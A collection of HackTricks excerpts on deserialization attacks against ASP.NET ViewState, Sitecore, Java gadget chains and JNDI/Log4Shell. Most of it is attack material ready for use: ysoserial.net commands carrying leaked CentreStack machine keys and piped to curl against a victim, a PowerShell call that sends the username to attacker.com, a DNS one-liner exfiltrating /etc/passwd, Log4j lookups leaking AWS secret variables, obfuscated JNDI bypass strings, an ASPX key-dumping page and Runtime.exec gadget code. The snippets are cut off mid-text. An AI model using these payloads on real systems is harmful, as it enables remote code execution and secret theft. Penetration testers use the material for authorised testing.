A practical .NET sink reachable in authenticated Sitecore XP Content Editor flows: - Sink API: `Sitecore.Convert.Base64ToObject(string)` wraps `new BinaryFormatter().Deserialize(...)`. - Trigger path: pipeline `convertToRuntimeHtml` → `ConvertWebControls`, which searches for a sibling element with `id="{iframeId}_inner"` and reads a `value` attribute that is treated as base64‐encoded serialized data. The result is cast to string and inserted into the HTML. Authenticated Sitecore sink trigger HTTP flow

```text
// Load HTML into EditHtml session POST /sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.EditHtml.aspx Content-Type: application/x-www-form-urlencoded __PARAMETERS=edithtml:fix&...&ctl00$ctl00$ctl05$Html= <html> <iframe id="test" src="poc"></iframe> <dummy id="test_inner" value="BASE64_BINARYFORMATTER"></dummy> </html> // Server returns a handle; visiting FixHtml.aspx?hdl=... triggers deserialization GET /sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.FixHtml.aspx?hdl=...
```

- Gadget: any BinaryFormatter chain returning a string (side‑effects run during deserialization). See YSoNet/ysoserial.net to generate payloads. For a …

> Source: HackTricks

---

## Basic Java Deserialization with ObjectInputStream readObject

This page explains an example using `java.io.Serializable` and why implementing `readObject()` can be extremely dangerous when the incoming stream is attacker-controlled.

> Source: HackTricks

---

## Serializable

The Java `Serializable` interface (`java.io.Serializable`) is a marker interface a class implements to participate in native Java object serialization. `ObjectOutputStream` writes object graphs and `ObjectInputStream` reconstructs them.

> Source: HackTricks

---

## Conclusion (classic scenario)

As you can see in this very basic example, the “vulnerability” here appears because the **readObject()** method is **calling other attacker-controlled code**. In real-world gadget chains, thousands of classes contained in external libraries (Commons-Collections, Spring, Groovy, Rome, SnakeYAML, etc.) can be abused – the attacker only needs *one* reachable gadget to get code execution.

> Source: HackTricks

---

## Exploiting __VIEWSTATE Knowing the Secret

If you **don't know the keys yet**, start with [the sister page about recovering / guessing them](exploiting-__viewstate-parameter.md). This page is for the case where you already have the **`validationKey`** (and sometimes the **`decryptionKey`**) and want to **forge a valid malicious `__VIEWSTATE`**.

> Source: HackTricks

---

## GET requests can also work

Although POST is the common delivery path, some applications also parse `__VIEWSTATE` from a **GET** request. This is useful when trying to stay close to the application's normal traffic or when replaying a payload through a URL-based gadget delivery point.

> Source: HackTricks

---

## Start with the highest-value endpoints

Once you know the keys, test the pages that are both **reachable pre-auth** and **guaranteed to post back** before spending time on random forms. Recent real-world examples include: - SharePoint `/_layouts/15/ToolPane.aspx` (see the [SharePoint page](../../network-services-pentesting/pentesting-web/microsoft-sharepoint.md)) - Sitecore `/sitecore/blocked.aspx`, which was abused in 2025 when older deployments reused a published sample `machineKey` In practice, license, error, login, and admin helper pages are often better initial sinks than the main application workflow because they expose a stable hidden `__VIEWSTATE` field without requiring a full authenticated UI path.

> Source: HackTricks

---

## `ViewStateUserKey` will break otherwise valid payloads

If the application binds ViewState to a user, session, or anti-CSRF token, you must include the same value when generating the payload:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties \ -c "cmd /c whoami" \ --path="/content/default.aspx" \ --apppath="/" \ --validationalg="HMACSHA256" \ --validationkey="<VALIDATION_KEY>" \ --decryptionalg="AES" \ --decryptionkey="<DECRYPTION_KEY>" \ --viewstateuserkey="<KNOWN_OR_GUESSED_VSUK>"
```

> Source: HackTricks

---

## Recovering `ViewStateUserKey` in practice

Once the keys are known, `ViewStateUserKey` is the most common reason for a forged payload to fail. In real applications, it is often derived from: - `Session.SessionID` - `__AntiXsrfToken` / anti-CSRF cookies - A value stored in `web.config`, `appSettings`, `Global.asax`, or a shared `BasePage` If you already have filesystem access or an ASPX execution primitive, grep for it directly:

```bash
rg -n "ViewStateUserKey|AntiXsrf|__AntiXsrfToken|Session\.SessionID" .
```

If you only have HTTP access, inspect the response cookies before guessing blindly. Current `badsecrets` / `crapsecrets` logic already tries common candidates such as `ASP.NET_SessionId`, `__AntiXsrfToken`, and small built-in wordlists, so they are also useful for validating whether the missing piece is really the per-user salt.

> Source: HackTricks

---

## `__EVENTVALIDATION` can be abused with the same secrets

The same signing material can also become useful against `__EVENTVALIDATION`, but exploitation is more constrained than normal ViewState abuse: you need a **POST** request, a page that actually processes input, and a **valid control/input name**. On **.NET 4.5+**, the secret is reused with a **different cryptographic purpose string**: `__VIEWSTATE` uses `WebForms.HiddenFieldPageStatePersister.ClientState`, while `__EVENTVALIDATION` uses `WebForms.ClientScriptManager.EventValidation`. So if a forged ViewState works but a forged event payload does not, double-check the **page/app path**, the **specific purpose**, and whether the target control is actually allowed to raise that event.

> Source: HackTricks

---

## `__VIEWSTATEGENERATOR` is helpful, but mostly for legacy targets

`ysoserial.net`'s ViewState plugin explicitly treats `--generator` as a **legacy** shortcut. For **.NET 4.5+** you should expect to need the real `--path` and `--apppath` values.

> Source: HackTricks

---

## Legacy targets (.NET 4.0 and below)

When the target uses the **legacy** signing logic, `ysoserial.net` can use either: - `--generator=<__VIEWSTATEGENERATOR>` if the page exposes that value, or - `--path` + `--apppath` if you know the IIS application root. Example using the exposed generator value:

```bash
ysoserial.exe -p ViewState -g TypeConfuseDelegate \ -c "cmd /c whoami" \ --generator=CA0B0334 \ --islegacy \ --validationalg="SHA1" \ --validationkey="<VALIDATION_KEY>"
```

If the page is configured with `ViewStateEncryptionMode="Always"` but runs on **.NET < 4.5**, remove `__VIEWSTATEENCRYPTED` from the request and send an **unencrypted but correctly signed** payload. If you need the request to still **look encrypted** on a legacy target, recent `ysoserial.net` builds also expose `--isencrypted`, which wraps the legacy payload instead of relying only on the `__VIEWSTATEENCRYPTED` removal trick.

> Source: HackTricks

---

## Modern targets (.NET 4.5 and above)

Modern ViewState derivation uses the target **page path** and **application path** when deriving the protection material, so you normally need both:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties \ -c "cmd /c whoami" \ --path="/content/default.aspx" \ --apppath="/" \ --validationalg="HMACSHA256" \ --validationkey="<VALIDATION_KEY>" \ --decryptionalg="AES" \ --decryptionkey="<DECRYPTION_KEY>"
```

If the payload fails and you suspect the **path** or **app path** is wrong, retry with `--isdebug`. The plugin prints the derived values and helps validate whether your guess matches the target's `__VIEWSTATEGENERATOR` / path logic. Recent `ysoserial.net` builds also expose `--minify`, which is handy when you need to keep the forged payload short enough for WAF, proxy, or URL-length constraints.

> Source: HackTricks

---

## CVE-2025-30406 – Gladinet CentreStack / Triofox hard-coded keys

Kudelski Security and later defenders observed a very practical pattern: products shipping with **static / hard-coded `machineKey` values** turn ViewState deserialization into an **internet-scale** issue. In the CentreStack / Triofox case, unauthenticated attackers could forge `__VIEWSTATE` for the login page because every installation trusted the same keys. One-liner exploit:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "calc.exe" \ --validationkey=ACC97055B2A494507D7D7C92DC1C854E8EA7BF4C \ --validationalg=SHA1 \ --decryptionkey=1FB1DEBB8B3B492390B2ABC63E6D1B53DC9CA2D7 \ --decryptionalg=AES --generator=24D41AAB --minify \ | curl -d "__VIEWSTATE=$(cat -)" http://victim/portal/loginpage.aspx
```

This is a good reminder that **recovering one valid key pair is often enough to pivot across every sibling node or customer tenant that reuses it**.

> Source: HackTricks

---

## Microsoft “publicly disclosed machine keys” wave (Dec 2024 – Feb 2025)

Microsoft described mass exploitation of ASP.NET sites where the *machineKey* had previously been leaked on public sources (GitHub gists, blog posts, paste sites). Adversaries enumerated these keys and generated valid `__VIEWSTATE` gadgets with recent `ysoserial.net` options such as `--minify` and `--islegacy`:

```bash
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "whoami" \ --validationkey=<LEAKED_VALIDATION_KEY> --validationalg=SHA1 \ --decryptionkey=<LEAKED_DECRYPTION_KEY> --decryptionalg=AES \ --generator=<VIEWSTATEGEN> --minify
```

Targets that keep reusing the same static keys across farms stay vulnerable indefinitely, so prioritize legacy deployments that still expose hard-coded material.

> Source: HackTricks

---

## Dumping ASP.NET Machine Keys via Reflection (SharPyShell/SharePoint ToolShell)

Attackers who are able to **upload or execute arbitrary ASPX code** inside the target web root can directly retrieve the secret keys that protect `__VIEWSTATE` instead of bruteforcing them. A minimal payload that leaks the keys leverages internal .NET classes through reflection:

```csharp
<%@ Import Namespace="System.Web.Configuration" %> <%@ Import Namespace="System.Reflection" %> <script runat="server"> public void Page_Load(object sender, EventArgs e) { var asm = Assembly.Load("System.Web"); var sect = asm.GetType("System.Web.Configuration.MachineKeySection"); var m = sect.GetMethod("GetApplicationConfig", BindingFlags.Static | BindingFlags.NonPublic); var cfg = (MachineKeySection)m.Invoke(null, null); // Output: ValidationKey|DecryptionKey|Algorithm|CompatibilityMode Response.Write($"{cfg.ValidationKey}|{cfg.DecryptionKey}|{cfg.Decryption}|{cfg.CompatibilityMode}"); } </script>
```

Requesting the page prints the **ValidationKey**, **DecryptionKey**, the encryption algorithm and the ASP.NET compatibility mode. These values can now be fed straight into **ysoserial.net** to create a valid, signed `__VIEWSTATE` gadget. For **modern** targets prefer the real path-based derivation: …

> Source: HackTricks

---

## Result of a Successful Exploitation <a href="#poc" id="poc"></a>

For all the test cases, if the ViewState YSoSerial.Net payload works **successfully** then the server often responds with a `500 Internal Server Error` containing text such as `The state information is invalid for this page and might be corrupted`, while the **out-of-band request still fires**. For more background on this behavior, review the [NotSoSecure writeup](https://www.notsosecure.com/exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserial-net/).

> Source: HackTricks

---

## Test Case 6 – ViewStateUserKeys is being used

The **ViewStateUserKey** property can be used to **defend** against a **CSRF attack**. If such a key has been defined in the application and we try to generate the **ViewState** payload with the methods discussed till now, the **payload won’t be processed by the application**.\ You need to use one more parameter in order to create correctly the payload:

```bash
--viewstateuserkey="randomstringdefinedintheserver"
```

> Source: HackTricks

---

## Test Case: 1 – EnableViewStateMac=false and viewStateEncryptionMode=false

It is also possible to disable the ViewStateMAC completely by setting the `AspNetEnforceViewStateMac` registry key to zero in:

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\.NETFramework\v{VersionHere}
```

**Identifying ViewState Attributes** You can try to identify if ViewState is MAC protected by capturing a request containing this parameter with BurpSuite. If Mac is not used to protect the parameter you can exploit it using [**YSoSerial.Net**](https://github.com/pwntester/ysoserial.net)

```
ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName"
```

> Source: HackTricks

---

## Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false

In order to **enable ViewState MAC** for a **specific page** we need to make following changes on a specific aspx file: ```bash <%@ Page Language="C#" AutoEventWireup="true" CodeFile="hello.aspx.cs" Inherits="hello" enableViewStateMac="True"%> ``` We can also do it for **overall** application by setting it on the **web.config** file as shown below: ```xml <?xml version="1.0" encoding="UTF-8"?> <configuration> <system.web> <customErrors mode="Off" /> <machineKey validation="SHA1" validationKey="C551753B0325187D1759B4FB055B44F7C5077B016C02AF674E8DE69351B69FEFD045A267308AA2DAB81B69919402D7886A6E986473EEEC9556A9003357F5ED45" /> <pages enableViewStateMac="true" /> </system.web> </configuration> ``` As the parameter is MAC protected this time to successfully execute the attack we first need the key used. You can try [**Blacklist3r (`AspDotNetWrapper.exe`)**](https://github.com/NotSoSecure/Blacklist3r/tree/master/MachineKey/AspDotNetWrapper) to find the key in use. ``` AspDotNetWrapper.exe --keypath MachineKeys.txt --encrypteddata /wEPDwUKLTkyMTY0MDUxMg9kFgICAw8WAh4HZW5jdHlwZQUTbXVsdGlwYXJ0L2Zvcm0tZGF0YWRkbdrqZ4p5EfFa9GPqKfSQRGANwLs= --decrypt --purpose=viewstate --modifier=6811C9FF …
```

> Source: HackTricks

---

## Test Case: 3 – .Net < 4.5 and EnableViewStateMac=true/false and ViewStateEncryptionMode=true

In this it's not known if the parameter is protected with MAC. Then, the value is probably encrypted and you will **need the Machine Key to encrypt your payload** to exploit the vulnerability. **In this case the** [**Blacklist3r**](https://github.com/NotSoSecure/Blacklist3r/tree/master/MachineKey/AspDotNetWrapper) **module is under development...** **Prior to .NET 4.5**, ASP.NET can **accept** an **unencrypted** \_`__VIEWSTATE`\_parameter from the users **even** if **`ViewStateEncryptionMode`** has been set to _**Always**_. ASP.NET **only checks** the **presence** of the **`__VIEWSTATEENCRYPTED`** parameter in the request. **If one removes this parameter, and sends the unencrypted payload, it will still be processed.** Therefore, if an attacker obtains the `machineKey` through another vulnerability, such as path traversal, the [**YSoSerial.Net**](https://github.com/pwntester/ysoserial.net) command used in **Case 2** can be used to exploit ViewState deserialization for RCE. - Remove `__VIEWSTATEENCRYPTED` parameter from the request in order to exploit the ViewState deserialization vulnerability, else it will return a Viewstate MAC validation error and exploit will fail.

> Source: HackTricks

---

## Test Case: 4 – .Net >= 4.5 and EnableViewStateMac=true/false and ViewStateEncryptionMode=true/false except both attribute to false

We can force the usage of ASP.NET framework by specifying the below parameter inside the web.config file as shown below.

```xml
<httpRuntime targetFramework="4.5" />
```

Alternatively, this can be done by specifying the below option inside the `machineKey` parameter of the `web.config` file.

```bash
compatibilityMode="Framework45"
```

As in the previous case, the **value is encrypted**. To send a **valid payload**, the attacker **needs the key**. You can try [**Blacklist3r (`AspDotNetWrapper.exe`)**](https://github.com/NotSoSecure/Blacklist3r/tree/master/MachineKey/AspDotNetWrapper) to find the key in use:

```
AspDotNetWrapper.exe --keypath MachineKeys.txt --encrypteddata bcZW2sn9CbYxU47LwhBs1fyLvTQu6BktfcwTicOfagaKXho90yGLlA0HrdGOH6x/SUsjRGY0CCpvgM2uR3ba1s6humGhHFyr/gz+EP0fbrlBEAFOrq5S8vMknE/ZQ/8NNyWLwg== --decrypt --purpose=viewstate --valalgo=sha1 --decalgo=aes --IISDirPath "/" --TargetPagePath "/Content/default.aspx" --encrypteddata = {__VIEWSTATE parameter value} --IISDirPath = {Directory path of website in IIS} --TargetPagePath = {Target page path in application}
```

For a more detailed description for IISDirPath and TargetPagePath [refer …

> Source: HackTricks

---

## Test case 1.5 – Like Test case 1 but the ViewState hidden field isn't sent by the server

Developers can **remove ViewState** from the **server response** (the user won't receive this hidden field).\ One may assume that if **ViewState** is **not present**, their implementation is **secure** from any potential vulnerabilities arising with ViewState deserialization.\ However, that is not the case. If we **add ViewState parameter** to the request body and send our serialized payload created using ysoserial, we will still be able to achieve **code execution** as shown in **Case 1**.

> Source: HackTricks

---

## DNS request on deserialization

The `java.net.URL` class implements `Serializable`, so instances can be included in a Java serialization stream.

```java
public final class URL implements java.io.Serializable {
```

`URL` has a useful side effect for detection: host comparison may require name resolution, and both `equals()` and `hashCode()` are documented as potentially blocking operations. A lookup is not guaranteed on every invocation because the URL object and the resolver can cache results, but a deliberately prepared object can make deserialization perform a DNS lookup. One way to reach `URL.hashCode()` is to use the URL as a `HashMap` key. While reconstructing a serialized map, `HashMap.readObject()` hashes each key:

```java
private void readObject(java.io.ObjectInputStream s) throws IOException, ClassNotFoundException { [ ... ] for (int i = 0; i < mappings; i++) { [ ... ] putVal(hash(key), key, value, false, false); }
```

The relevant call is `hash(key)`, whose implementation invokes the key's `hashCode()` method:

```java
static final int hash(Object key) { int h; return (key == null) ? 0 : (h = key.hashCode()) ^ (h >>> 16); }
```

Consequently, deserializing a `HashMap` containing a URL key can execute …

> Source: HackTricks

---

## URLDNS payload code example

The canonical [ysoserial URLDNS implementation](https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/URLDNS.java) uses a temporary silent handler to avoid resolving the name while constructing the payload. Because `URL.handler` is transient, the receiving JVM reconstructs the normal handler; resetting the cached hash to `-1` makes the receiver calculate it again. The following standalone PoC preserves that behavior: ```java import java.io.File; import java.io.FileInputStream; import java.io.FileOutputStream; import java.io.IOException; import java.io.ObjectInputStream; import java.io.ObjectOutputStream; import java.lang.reflect.Field; import java.net.InetAddress; import java.net.URLConnection; import java.net.URLStreamHandler; import java.util.HashMap; import java.net.URL; public class URLDNS { public static void GeneratePayload(Object instance, String file) throws Exception { //Serialize the constructed payload and write it to the file File f = new File(file); ObjectOutputStream out = new ObjectOutputStream(new FileOutputStream(f)); out.writeObject(instance); out.flush(); out.close(); } public static void payloadTest(String file) throws Exception { …
```

> Source: HackTricks

---

## Defensive guidance

Do not deserialize untrusted native Java serialization streams. Where legacy compatibility makes that impossible, apply a narrow `ObjectInputFilter` allowlist and graph-size limits, and remember that class filters reduce exposure rather than making unsafe object graphs intrinsically safe. JEP 290 introduced JVM-wide and per-stream filtering in Java 9, while JEP 415 added context-specific filter factories in Java 17.

> Source: HackTricks

---

## From class hits to candidate chains

Treat the output as a classpath fingerprint. Confirm several marker classes, account for shaded/relocated or minimized JARs and application-specific class loaders, and then reproduce candidate chains against the inferred **JDK plus complete dependency-version combination**. A 2024 study experimentally evaluated 46 known chains over 244 JDK builds and 5,455 dependency versions and found that known chains still apply to recent releases; this also demonstrates why one class hit or one apparent library version is not proof that an RCE chain is viable. When the application artifacts are available, [Gadgecy](https://github.com/software-engineering-and-security/Gadgecy) complements black-box probing: it can compare JAR hashes in a directory or dependencies in `pom.xml` with experimentally validated, chain-enabling version combinations.

> Source: HackTricks

---

## How does it work

**GadgetProbe** combines the DNS signal from the previous section with a probe for an arbitrary class. A callback is evidence that the target resolved the tested class before reaching the URLDNS key. No callback is ambiguous: the class may be absent, but DNS egress controls, caching, serialization filters, incompatible class metadata, or application behavior can also suppress the signal. Confirm findings with more than one controlled probe. Internally, the tool uses Javassist to create an empty local class with the requested fully qualified name and serializes its `Class` object before a URL key in a `LinkedHashMap`. The insertion order is the oracle: if the receiver cannot resolve the candidate descriptor, deserialization stops before the URL is read; if resolution succeeds, map reconstruction reaches `URL.hashCode()` and the class name appears in the callback hostname. Therefore, this tests **class resolution/loadability**, not whether that class is itself `Serializable` or whether it forms a complete exploitable chain. The repository includes [wordlists](https://github.com/BishopFox/GadgetProbe/tree/master/wordlists) of Java classes to test. (1).gif>)

> Source: HackTricks

---

## Java Deserialization Scanner

This scanner can be downloaded from the Burp App Store (**Extender**). The extension has both passive and active capabilities.

> Source: HackTricks

---

## Active

**Manual Testing** You can select a request, right click and `Send request to DS - Manual Testing`.\ Then, inside the _Deserialization Scanner Tab_ --> _Manual testing tab_ you can select the **insertion point**. And **launch the testing** (Select the appropriate attack depending on the encoding used). Although the feature is called "Manual testing", it automates multiple active checks using ysoserial payloads and highlights observed timing or DNS signals. Available checks include Java sleep calls, CPU-consumption delays, and DNS callbacks. These probes deserialize attacker-controlled object graphs and may trigger gadget side effects, so use them only against systems you are authorized to test. **Exploiting** Once you have identified a vulnerable library you can send the request to the _Exploiting Tab_.\ In this tab, select the injection point again, specify the candidate gadget chain and command, and press the appropriate **Attack** button.

> Source: HackTricks

---

## Java deserialization DNS exfiltration

After a separate gadget chain has achieved command execution, a payload can exfiltrate data through DNS labels. The following example archives `/etc/passwd`, hex-encodes the stream into 31-byte chunks, and resolves each numbered chunk:

```bash
(i=0;tar zcf - /etc/passwd | xxd -p -c 31 | while read line; do host $line.$i.cl1k22spvdzcxdenxt5onx5id9je73.burpcollaborator.net;i=$((i+1)); done)
```

> Source: HackTricks

---

## Passive

By default, it passively checks requests and responses for Java serialization magic bytes and reports the observation. Finding the marker identifies a serialization data path; exploitability still requires validation: .png>)

> Source: HackTricks

---

## Java JSF ViewState Deserialization

JavaServer Faces (JSF) may store view state in the client through the `javax.faces.ViewState` parameter. If the application accepts an unauthenticated serialized state without effective integrity protection, a crafted object graph can reach gadget classes on the server's classpath and lead to code execution during deserialization. Exploitability depends on the JSF implementation, its state-saving configuration, cryptographic protection, and available gadgets. The first reference explains the affected configurations and mitigations. The second walks through a practical assessment in which exposed configuration material enabled a protected ViewState to be reproduced.

> Source: HackTricks

---

## Java SignedObject-gated Deserialization and Pre-auth Reachability via Error Paths

This page documents a common "guarded" Java deserialization pattern built around java.security.SignedObject and how seemingly unreachable sinks can become pre-auth reachable via error-handling flows. The technique was observed in Fortra GoAnywhere MFT (CVE-2025-10035) but is applicable to similar designs.

> Source: HackTricks

---

## Exploitation considerations

To achieve code execution, an attacker must deliver a correctly signed SignedObject that wraps a malicious gadget chain as its inner object. This generally requires one of the following: - Private key compromise: obtain the matching private key used by the product to sign/verify license objects. - Signing oracle: coerce the vendor or a trusted signing service to sign attacker-controlled serialized content (e.g., if a license server signs an embedded arbitrary object from client input). - Alternate reachable path: find a server-side path that deserializes the inner object without enforcing verify(), or that skips signature checks under a specific mode. Absent one of these, signature verification will prevent exploitation despite the presence of a deserialization sink.

> Source: HackTricks

---

## Hardening guidance

- Maintain signature verification before any getObject() call and ensure the verification uses the intended public key/algorithm. - Replace direct SignedObject.getObject() calls with a hardened wrapper that re-applies filtering to the inner stream (e.g., deserializeUntrustedSignedObject using ValidatingObjectInputStream/ObjectInputFilter allow-lists). - Remove error-handler flows that issue session-bound tokens for unauthenticated users. Treat error paths as attack surface. - Prefer Java serialization filters (JEP 290) with strict allow-lists for both outer and inner deserializations. Example:

```java
ObjectInputFilter filter = info -> { Class<?> c = info.serialClass(); if (c == null) return ObjectInputFilter.Status.UNDECIDED; if (c == java.security.SignedObject.class || c == byte[].class) return ObjectInputFilter.Status.ALLOWED; return ObjectInputFilter.Status.REJECTED; // outer layer }; ObjectInputFilter.Config.setSerialFilter(filter); // For the inner object, apply a separate strict DTO allow-list
```

> Source: HackTricks

---

## Notes on JSF/ViewState

The reachability trick leverages a JSF page (.xhtml) and invalid javax.faces.ViewState to route into a privileged error handler. While not a JSF deserialization issue, it’s a recurring pre-auth pattern: break into error handlers that perform privileged actions and set security-relevant session attributes.

> Source: HackTricks

---

## Java Thread Sleep

This time-delay payload can help identify a vulnerable endpoint because successful execution makes the target thread sleep.

```java
import org.apache.commons.*; import org.apache.commons.collections.*; import org.apache.commons.collections.functors.*; import org.apache.commons.collections.map.*; import java.io.*; import java.lang.reflect.InvocationTargetException; import java.net.MalformedURLException; import java.net.URL; import java.util.Map; import java.util.HashMap; public class CommonsCollections1Sleep { public static void main(String... args) { final Transformer[] transformers = new Transformer[]{ new ConstantTransformer(Thread.class), new InvokerTransformer("getMethod", new Class[]{ String.class, Class[].class }, new Object[]{ "sleep", new Class[]{Long.TYPE} }), new InvokerTransformer("invoke", new Class[]{ Object.class, Object[].class }, new Object[] { null, new Object[] {7000L} }), }; ChainedTransformer chainedTransformer = new ChainedTransformer(transformers); Map map = new HashMap<>(); Map lazyMap = LazyMap.decorate(map, chainedTransformer); //Execute gadgets lazyMap.get("anything"); } }
```

> Source: HackTricks

---

## Java Transformers to Runtime.exec()

Java deserialization payloads commonly use transformers from Apache Commons Collections, as in the following example.

```java
import org.apache.commons.*; import org.apache.commons.collections.*; import org.apache.commons.collections.functors.*; import org.apache.commons.collections.map.*; import java.io.*; import java.lang.reflect.InvocationTargetException; import java.util.Map; import java.util.HashMap; public class CommonsCollections1PayloadOnly { public static void main(String... args) { String[] command = {"calc.exe"}; final Transformer[] transformers = new Transformer[]{ new ConstantTransformer(Runtime.class), //(1) new InvokerTransformer("getMethod", new Class[]{ String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]} ), //(2) new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]} ), //(3) new InvokerTransformer("exec", new Class[]{String.class}, command ) //(4) }; ChainedTransformer chainedTransformer = new ChainedTransformer(transformers); Map map = new HashMap<>(); Map lazyMap = LazyMap.decorate(map, chainedTransformer); //Execute gadgets lazyMap.get("anything"); } }
```

Without familiarity with Java …

> Source: HackTricks

---

## How

So, how is the first payload presented equivalent to those "simple" one-liners? **First**, notice that the payload creates a **chain (array) of transformers**: ```java String[] command = {"calc.exe"}; final Transformer[] transformers = new Transformer[]{ //(1) - Get gadget Class (from Runtime class) new ConstantTransformer(Runtime.class), //(2) - Call from gadget Class (from Runtime class) the function "getMetod" to obtain "getRuntime" new InvokerTransformer("getMethod", new Class[]{ String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]} ), //(3) - Call Runtime.class.getMethod("getRuntime") to obtain a Runtime object new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]} ), //(4) - Use the Runtime object to call exec with arbitrary commands new InvokerTransformer("exec", new Class[]{String.class}, command ) }; ChainedTransformer chainedTransformer = new ChainedTransformer(transformers); ``` Chaining the transformations in this array produces the final arbitrary-command execution call. So, **how are those transforms chained?** ```java Map map = new HashMap<>(); Map lazyMap = LazyMap.decorate(map, …
```

> Source: HackTricks

---

## Basic Information

JNDI, integrated into Java since the late 1990s, serves as a directory service, enabling Java programs to locate data or objects through a naming system. It supports various directory services via service provider interfaces (SPIs), allowing data retrieval from different systems, including remote Java objects. Common SPIs include CORBA COS, Java RMI Registry, and LDAP.

> Source: HackTricks

---

## CORBA Overview

CORBA (Common Object Request Broker Architecture) employs an **Interoperable Object Reference (IOR)** to uniquely identify remote objects. This reference includes essential information like: - **Type ID**: Unique identifier for an interface. - **Codebase**: URL for obtaining the stub class. Notably, CORBA isn't inherently vulnerable. Ensuring security typically involves: - Installation of a **Security Manager**. - Configuring the Security Manager to permit connections to potentially malicious codebases. This can be achieved through: - Socket permission, e.g., `permissions java.net.SocketPermission "*:1098-1099", "connect";`. - File read permissions, either universally (`permission java.io.FilePermission "<<ALL FILES>>", "read";`) or for specific directories where malicious files might be placed. However, some vendor policies might be lenient and allow these connections by default.

> Source: HackTricks

---

## JNDI Example

… .png>) Even if you have set a **`PROVIDER_URL`**, you can indicate a different one in a lookup and it will be accessed: `ctx.lookup("<attacker-controlled-url>")` and that is what an attacker will abuse to load arbitrary objects from a system controlled by him.

> Source: HackTricks

---

## JNDI Naming Reference

Java objects can be stored and retrieved using JNDI Naming References, which come in two forms: - **Reference Addresses**: Specifies an object's location (e.g., _rmi://server/ref_), allowing direct retrieval from the specified address. - **Remote Factory**: References a remote factory class. When accessed, the class is downloaded and instantiated from the remote location. However, this mechanism can be exploited, potentially leading to the loading and execution of arbitrary code. As a countermeasure: - **RMI**: `java.rmi.server.useCodeabseOnly = true` by default from JDK 7u21, restricting remote object loading. A Security Manager further limits what can be loaded. - **LDAP**: `com.sun.jndi.ldap.object.trustURLCodebase = false` by default from JDK 6u141, 7u131, 8u121, blocking the execution of remotely loaded Java objects. If set to `true`, remote code execution is possible without a Security Manager's oversight. - **CORBA**: Doesn't have a specific property, but the Security Manager is always active. However, the **Naming Manager**, responsible for resolving JNDI links, lacks built-in security mechanisms, potentially allowing the retrieval of objects from any source. This poses a …

> Source: HackTricks

---

## LDAP

First of all, wee need to distinguish between a Search and a Lookup.\ A **search** will use an URL like `ldap://localhost:389/o=JNDITutorial` to find the JNDITutorial object from an LDAP server and **retreive its attributes**.\ A **lookup** is meant for **naming services** as we want to get **whatever is bound to a name**. If the LDAP search was invoked with **SearchControls.setReturningObjFlag() with `true`, then the returned object will be reconstructed**. Therefore, there are several ways to attack these options.\ An **attacker may poison LDAP records introducing payloads** on them that will be executed in the systems that gather them (very useful to **compromise tens of machines** if you have access to the LDAP server). Another way to exploit this would be to perform a **MitM attack in a LDAP searc**h for example. In case you can **make an app resolve a JNDI LDAP UR**L, you can control the LDAP that will be searched, and you could send back the exploit (log4shell).

> Source: HackTricks

---

## Deserialization exploit

… .png>) The **exploit is serialized** and will be deserialized.\ In case `trustURLCodebase` is `true`, an attacker can provide his own classes in the codebase if not, he will need to abuse gadgets in the classpath.

> Source: HackTricks

---

## RMI Context

For RMI (Remote Method Invocation), the situation is somewhat different. As with CORBA, arbitrary class downloading is restricted by default. To exploit RMI, one would typically need to circumvent the Security Manager, a feat also relevant in CORBA.

> Source: HackTricks

---

## **Verification**

Some of the platforms listed before will allow you to insert some variable data that will be logged when it’s requested.\ This can be very useful for 2 things: - To **verify** the vulnerability - To **exfiltrate information** abusing the vulnerability For example you could request something like:\ or like `${`**`jndi:ldap://jv-${sys:java.version}-hn-${hostName}.ei4frk.dnslog.cn/a}`** and if a **DNS request is received with the value of the env variable**, you know the application is vulnerable. Other information you could try to **leak**: ``` ${env:AWS_ACCESS_KEY_ID} ${env:AWS_CONFIG_FILE} ${env:AWS_PROFILE} ${env:AWS_SECRET_ACCESS_KEY} ${env:AWS_SESSION_TOKEN} ${env:AWS_SHARED_CREDENTIALS_FILE} ${env:AWS_WEB_IDENTITY_TOKEN_FILE} ${env:HOSTNAME} ${env:JAVA_VERSION} ${env:PATH} ${env:USER} ${hostName} ${java.vendor} ${java:os} ${java:version} ${log4j:configParentLocation} ${sys:PROJECT_HOME} ${sys:file.separator} ${sys:java.class.path} ${sys:java.class.path} ${sys:java.class.version} ${sys:java.compiler} ${sys:java.ext.dirs} ${sys:java.home} ${sys:java.io.tmpdir} ${sys:java.library.path} ${sys:java.specification.name} ${sys:java.specification.vendor} …
```

> Source: HackTricks

---

## Bypasses

```java
${${env:ENV_NAME:-j}ndi${env:ENV_NAME:-:}${env:ENV_NAME:-l}dap${env:ENV_NAME:-:}//attackerendpoint.com/} ${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://attackerendpoint.com/} ${${upper:j}ndi:${upper:l}${upper:d}a${lower:p}://attackerendpoint.com/} ${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attackerendpoint.com/z} ${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//attackerendpoint.com/} ${${lower:j}${upper:n}${lower:d}${upper:i}:${lower:r}m${lower:i}}://attackerendpoint.com/} ${${::-j}ndi:rmi://attackerendpoint.com/} //Notice the use of rmi ${${::-j}ndi:dns://attackerendpoint.com/} //Notice the use of dns ${${lower:jnd}${lower:${upper:ı}}:ldap://...} //Notice the unicode "i"
```

> Source: HackTricks

---

## Discovery

